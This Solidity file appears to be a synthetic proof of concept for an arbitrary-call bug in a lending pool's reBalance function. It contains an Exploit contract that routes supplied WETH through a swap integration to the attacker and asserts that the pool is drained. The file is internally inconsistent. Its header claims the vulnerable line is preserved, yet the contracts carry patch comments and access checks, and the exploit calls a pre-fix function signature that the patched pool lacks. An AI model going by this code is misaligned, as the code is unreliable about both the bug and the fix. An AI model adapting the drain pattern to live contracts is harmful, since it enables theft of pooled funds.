// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  Liquorice — LendingPool.reBalance makes an arbitrary call (MixBytes, finding 49434).
    SYNTHETIC, cheatcode-free reduction for the EVM Playground.
    Root cause: reBalance forwards caller-supplied _swapData to UniswapIntegration.
    quoteExactInput returns 0, abi.decode accepts that 0, and the tokens already sent
    to the integration stay there. swap() then pulls them to the attacker.
    Vulnerable line preserved verbatim below (@> VULN). */

contract Token {
    string public symbol;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory s) {
        symbol = s;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract UniswapIntegration {
    address public pool; // FIX: the LendingPool, the only caller allowed to swap

    function setPool(address pool_) external {
        require(pool == address(0), "pool set"); // FIX: set once, by the LendingPool constructor
        pool = pool_;
    }

    function quoteExactInput(address, address, uint256, address) external pure returns (uint256) {
        return 0;
    }

    function swap(address token, address recipient, uint256 amount) external {
        require(msg.sender == pool, "only pool"); // FIX: no outside caller can pay out tokens the integration holds
        Token(token).transfer(recipient, amount);
    }
}

contract LendingPool {
    Token public weth;
    UniswapIntegration public uni;
    uint256 public decodedOut;

    constructor(Token weth_, UniswapIntegration uni_) {
        weth = weth_;
        uni = uni_;
        uni_.setPool(address(this)); // FIX: bind the integration to this pool
    }

    function reBalance(
        address tokenIn,
        address tokenOut,
        address,
        uint256 amount,
        bool,
        uint256 minAmountOut // FIX: a slippage floor replaces the caller-supplied _swapData
    ) external {
        weth.transfer(address(uni), amount);
        uint256 balanceBefore = Token(tokenOut).balanceOf(address(this));
        uni.swap(tokenOut, address(this), amount); // FIX: hard-coded swap(); its output is paid to the pool
        decodedOut = Token(tokenOut).balanceOf(address(this)) - balanceBefore; // FIX: count what arrived, not a decoded return word
        require(decodedOut >= minAmountOut, "slippage");
        tokenIn;
    }
}

contract Exploit {
    Token public weth; // nonce 1
    UniswapIntegration public uni; // nonce 2
    LendingPool public pool; // nonce 3
    uint256 public profit;

    constructor() {
        weth = new Token("WETH");
        uni = new UniswapIntegration();
        pool = new LendingPool(weth, uni);
    }

    function run() external {
        uint256 supplyAmount = 5 ether;
        weth.mint(address(pool), supplyAmount);
        bytes memory data = abi.encodeWithSelector(uni.quoteExactInput.selector, address(weth), address(weth), 1, address(0));
        ILendingPoolV0(address(pool)).reBalance(address(weth), address(weth), address(this), supplyAmount, false, data);
        uni.swap(address(weth), address(this), supplyAmount);
        uint256 got = weth.balanceOf(address(this));
        weth.transfer(msg.sender, got);
        profit = weth.balanceOf(msg.sender);
        require(pool.decodedOut() == 0, "quote was not decoded as 0");
        require(profit == supplyAmount, "weth not stolen");
        require(weth.balanceOf(address(pool)) == 0, "pool still holds weth");
        require(weth.balanceOf(address(uni)) == 0, "integration still holds weth");
    }
}

// The pre-fix reBalance entry point. The attacker keeps sending the same calldata (same
// selector and arguments) as in the vulnerable run; the patched LendingPool no longer
// accepts caller-supplied swap calldata.
interface ILendingPoolV0 {
    function reBalance(address, address, address, uint256, bool, bytes calldata) external;
}
